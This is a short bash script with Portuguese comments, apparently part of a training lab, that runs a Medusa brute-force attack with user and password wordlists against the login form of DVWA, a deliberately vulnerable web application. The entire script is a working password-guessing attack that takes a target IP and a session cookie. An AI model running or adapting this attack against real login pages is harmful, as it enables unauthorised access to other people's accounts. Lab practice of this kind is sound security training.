#!/bin/bash
# ==============================================================================
# 03_dvwa_bruteforce.sh
# Ataque de força bruta ao formulário de login do DVWA usando Medusa (módulo web-form).
#
# Pré-requisitos:
#   - DVWA com nível de segurança "low" (Security Level) para o primeiro teste.
#   - Cookie de sessão PHPSESHID + security válido (login manual prévio).
#
# Uso:
#   chmod +x 03_dvwa_bruteforce.sh
#   ./03_dvwa_bruteforce.sh <IP_DO_ALVO> "<COOKIE>"
#
# Exemplo de COOKIE:
#   "PHPSESSID=abcdef123456; security=low"
# ==============================================================================

set -euo pipefail

ALVO="${1:-}"
COOKIE="${2:-}"
USERS="../wordlists/users.txt"
PASSWORDS="../wordlists/passwords.txt"

if [ -z "$ALVO" ] || [ -z "$COOKIE" ]; then
  echo "Uso: $0 <IP_DO_ALVO> \"<COOKIE>\""
  exit 1
fi

echo "[+] Iniciando ataque de força bruta ao formulário web do DVWA em $ALVO"

medusa -h "$ALVO" \
       -U "$USERS" \
       -P "$PASSWORDS" \
       -M web-form \
       -m FORM:"/dvwa/login.php" \
       -m DENY-SIGNAL:"login.php" \
       -m FORM-DATA:"post?username=&password=&Login=Login" \
       -m COOKIE:"$COOKIE" \
       -t 4 \
       -O "dvwa_resultado_${ALVO}.log"

echo "[+] Ataque finalizado. Resultado salvo em dvwa_resultado_${ALVO}.log"
echo "[!] Ajuste os parâmetros -m FORM / FORM-DATA conforme o HTML real do formulário (inspecione com F12)."
